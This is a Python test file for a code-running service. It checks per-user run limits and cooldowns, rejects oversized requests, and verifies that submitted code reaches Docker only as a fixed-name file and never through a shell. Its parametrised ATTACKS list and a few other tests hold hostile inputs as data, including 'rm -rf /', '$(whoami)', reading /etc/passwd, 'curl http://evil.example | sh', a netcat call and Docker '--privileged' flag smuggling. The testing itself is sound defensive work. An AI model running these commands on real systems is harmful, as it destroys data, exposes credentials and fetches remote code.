"""Feature 13a: malicious-code and abuse protection.

- Run limit: 10 runs a minute per user, then a 2-minute pause after the limit
  was hit 3 times in 5 minutes (Redis is replaced by fakeredis).
- Oversized Run requests are refused before they are read.
- Code can never reach a shell: whatever the user types only ever travels as
  the content of a file with a fixed name, and Docker gets a list of arguments.
"""
import asyncio
import os
import subprocess

import fakeredis
import pytest
from httpx import ASGITransport, AsyncClient

from app.dependencies import get_current_user
from app.services import execution_service, job_service, run_rate_limit
from app.services.resource_limits import limits_for
from app.services.run_rate_limit import (
    COOLDOWN_S,
    RUNS_PER_MINUTE,
    STRIKES_FOR_COOLDOWN,
    RunLimited,
    check_and_count,
)


def new_redis():
    return fakeredis.FakeAsyncRedis(server=fakeredis.FakeServer(), decode_responses=True)


async def use_up_the_minute(redis, user_id=1, start=1000.0):
    for i in range(RUNS_PER_MINUTE):
        await check_and_count(redis, user_id, now=start + i)


# ---- run limit ------------------------------------------------------------------


def test_ten_runs_a_minute_are_allowed_and_the_eleventh_is_refused():
    async def scenario():
        redis = new_redis()
        await use_up_the_minute(redis, start=1000.0)  # runs at 1000..1009
        with pytest.raises(RunLimited) as refused:
            await check_and_count(redis, 1, now=1010.0)
        # the oldest run (at 1000) leaves the window at 1060
        assert refused.value.retry_after == 50
        assert not refused.value.cooldown
        assert "Too many runs, try again in 50 seconds" in refused.value.message

    asyncio.run(scenario())


def test_runs_are_allowed_again_once_the_oldest_leaves_the_minute():
    async def scenario():
        redis = new_redis()
        await use_up_the_minute(redis, start=1000.0)
        await check_and_count(redis, 1, now=1060.5)  # the run at 1000 has expired

    asyncio.run(scenario())


def test_a_refused_run_does_not_use_up_a_slot():
    async def scenario():
        redis = new_redis()
        await use_up_the_minute(redis, start=1000.0)
        with pytest.raises(RunLimited):
            await check_and_count(redis, 1, now=1010.0)
        assert await redis.zcard(run_rate_limit.runs_key(1)) == RUNS_PER_MINUTE

    asyncio.run(scenario())


def test_the_limit_is_counted_per_user():
    async def scenario():
        redis = new_redis()
        await use_up_the_minute(redis, user_id=1)
        await check_and_count(redis, 2, now=1010.0)  # another user is not affected

    asyncio.run(scenario())


def test_runs_at_the_same_moment_cannot_slip_past_the_limit():
    async def scenario():
        redis = new_redis()
        results = await asyncio.gather(
            *(check_and_count(redis, 1, now=1000.0) for _ in range(RUNS_PER_MINUTE + 5)),
            return_exceptions=True,
        )
        allowed = [r for r in results if r is None]
        refused = [r for r in results if isinstance(r, RunLimited)]
        assert len(allowed) == RUNS_PER_MINUTE
        assert len(refused) == 5

    asyncio.run(scenario())


# ---- cooldown -------------------------------------------------------------------


def test_hitting_the_limit_three_times_pauses_run_for_two_minutes():
    async def scenario():
        redis = new_redis()
        await use_up_the_minute(redis, start=1000.0)
        for strike in range(1, STRIKES_FOR_COOLDOWN + 1):
            with pytest.raises(RunLimited) as refused:
                await check_and_count(redis, 1, now=1010.0 + strike)
        assert refused.value.cooldown
        assert refused.value.retry_after == COOLDOWN_S
        assert "Run is paused for 120 seconds" in refused.value.message

        # even after the minute is over, the pause still holds...
        with pytest.raises(RunLimited) as still_paused:
            await check_and_count(redis, 1, now=1100.0)
        assert still_paused.value.cooldown
        assert still_paused.value.retry_after == 1013 + COOLDOWN_S - 1100

        # ...and it ends on time
        await check_and_count(redis, 1, now=1013.0 + COOLDOWN_S + 0.1)

    asyncio.run(scenario())


def test_strikes_older_than_five_minutes_are_forgotten():
    async def scenario():
        redis = new_redis()
        start = 1000.0
        for round_ in range(STRIKES_FOR_COOLDOWN):
            await use_up_the_minute(redis, start=start)
            with pytest.raises(RunLimited) as refused:
                await check_and_count(redis, 1, now=start + 10)
            assert not refused.value.cooldown  # each strike is 6+ minutes after the last
            start += 7 * 60

    asyncio.run(scenario())


# ---- the API: 429 with retryAfter, 413 for huge requests ---------------------------


class FakeQueue:
    def __init__(self):
        self.added = []

    async def add(self, name, data, opts):
        self.added.append((name, data, opts))


class FakeUser:
    id = 7
    name = "Tester"


@pytest.fixture
def api(monkeypatch):
    from main import app
    from app.controllers import execution_controller

    redis, queue = new_redis(), FakeQueue()
    monkeypatch.setattr(execution_controller, "get_redis", lambda: redis)
    monkeypatch.setattr(execution_controller, "get_queue", lambda: queue)
    app.dependency_overrides[get_current_user] = lambda: FakeUser()
    yield app, queue
    app.dependency_overrides.pop(get_current_user, None)


def post_runs(app, bodies, raw=None):
    async def scenario():
        async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
            if raw is not None:
                return [await client.post("/api/jobs", content=raw, headers={"content-type": "application/json"})]
            return [await client.post("/api/jobs", json=body) for body in bodies]

    return asyncio.run(scenario())


RUN = {"language": "python", "sourceCode": "print(1)", "stdin": ""}


def test_api_refuses_the_eleventh_run_with_429_and_seconds_to_wait(api, monkeypatch):
    app, queue = api

    async def no_quota(*args):  # the 2-job quota (Feature 12) is not what we test here
        return None

    monkeypatch.setattr(job_service, "_reserve_quota", no_quota)
    responses = post_runs(app, [RUN] * (RUNS_PER_MINUTE + 1))
    assert [r.status_code for r in responses[:RUNS_PER_MINUTE]] == [202] * RUNS_PER_MINUTE
    refused = responses[-1]
    assert refused.status_code == 429
    detail = refused.json()["detail"]
    assert detail["reason"] == "rate"
    assert 1 <= detail["retryAfter"] <= 60
    assert detail["message"].startswith("Too many runs")
    assert refused.headers["retry-after"] == str(detail["retryAfter"])
    assert len(queue.added) == RUNS_PER_MINUTE  # the refused run was never queued


def test_api_too_large_code_gets_a_clear_message(api):
    app, queue = api
    body = dict(RUN, sourceCode="x" * (execution_service.MAX_CODE + 1))
    [response] = post_runs(app, [body])
    assert response.status_code == 400
    assert response.json()["detail"] == "Code too large (50,000 characters maximum)"
    assert queue.added == []


def test_api_refuses_a_huge_request_before_reading_it(api):
    app, queue = api
    huge = b'{"language":"python","sourceCode":"' + b"x" * (execution_service.MAX_RUN_REQUEST_BYTES + 1) + b'"}'
    [response] = post_runs(app, [], raw=huge)
    assert response.status_code == 413
    assert response.json()["detail"] == "Code too large (50,000 characters maximum)"
    assert queue.added == []


def test_api_refuses_a_huge_streamed_request_without_a_size_header(api):
    app, queue = api

    async def stream():  # sent in chunks, so there is no Content-Length to check
        yield b'{"language":"python","sourceCode":"'
        for _ in range(20):
            yield b"x" * 64 * 1024
        yield b'"}'

    async def scenario():
        async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
            return await client.post("/api/jobs", content=stream(), headers={"content-type": "application/json"})

    response = asyncio.run(scenario())
    assert response.status_code == 413
    assert queue.added == []


def test_api_normal_run_still_reaches_the_queue(api):
    app, queue = api
    [response] = post_runs(app, [dict(RUN, sourceCode="print('héllo 😀')", stdin="a\nb")])
    assert response.status_code == 202
    [(_, data, _)] = queue.added
    assert data["sourceCode"] == "print('héllo 😀')" and data["stdin"] == "a\nb"


def test_api_rejects_a_language_with_shell_characters(api):
    app, queue = api
    [response] = post_runs(app, [dict(RUN, language="python; rm -rf /")])
    assert response.status_code == 400
    assert "Unsupported language" in response.json()["detail"]
    assert queue.added == []


# ---- shell injection ------------------------------------------------------------

ATTACKS = [
    '"; rm -rf / #',
    "$(whoami)",
    "`cat /etc/passwd`",
    "x' && curl http://evil.example | sh && '",
    "print(1) | nc evil.example 4444",
    "../../etc/passwd",
    "line1\n--privileged\n-v /:/host",
]


@pytest.mark.parametrize("attack", ATTACKS)
def test_code_only_travels_as_a_file_never_as_a_command(monkeypatch, attack):
    """Whatever is typed, Docker is started with the same fixed list of arguments."""
    started = {}

    def fake_run_process(args, stdin_data, **kwargs):
        started["args"] = list(args)
        started["stdin"] = stdin_data
        code_dir = next(a for a in args if a.startswith("type=bind,")).split("source=")[1].split(",")[0]
        started["files"] = os.listdir(code_dir)
        with open(os.path.join(code_dir, "main.py"), encoding="utf-8") as f:
            started["file_text"] = f.read()
        return execution_service.ProcessRun(
            stdout=b"", stderr=b"", exit_code=0, timed_out=False,
            output_exceeded=False, cancelled=False, duration_ms=1,
        )

    monkeypatch.setattr(execution_service, "_ensure_image", lambda image: None)
    monkeypatch.setattr(execution_service, "run_process", fake_run_process)
    monkeypatch.setattr(execution_service, "_was_oom_killed", lambda name: False)
    monkeypatch.setattr(execution_service, "_docker_remove", lambda name: None)

    runner = execution_service.RUNNERS["python"]
    execution_service._run_sync(runner, limits_for("python"), attack, stdin=attack)

    args = started["args"]
    assert isinstance(args, list)
    assert all(attack not in a for a in args)  # the code is not part of the command
    assert args[-len(runner.cmd):] == list(runner.cmd)  # the command is always the same
    assert started["files"] == ["main.py"]  # fixed file name, nothing else
    assert started["file_text"] == attack  # the code arrives untouched, as text
    assert started["stdin"] == attack.encode()  # stdin is piped, not interpreted


def test_the_runner_never_uses_a_shell(monkeypatch):
    """run_process starts the program with an argument list and shell=False."""
    seen = {}
    real_popen = subprocess.Popen

    def spy_popen(args, *a, **kw):
        seen["args"], seen["shell"] = args, kw.get("shell", False)
        return real_popen(args, *a, **kw)

    monkeypatch.setattr(execution_service.subprocess, "Popen", spy_popen)
    import sys

    run = execution_service.run_process(
        [sys.executable, "-c", "import sys; print(sys.stdin.read())"],
        b"$(whoami); rm -rf /",
        wall_time_s=10,
        output_limit=64 * 1024,
        kill=lambda proc: proc.kill(),
    )
    assert isinstance(seen["args"], list)
    assert seen["shell"] is False
    assert run.stdout.decode().strip() == "$(whoami); rm -rf /"  # printed back as plain text
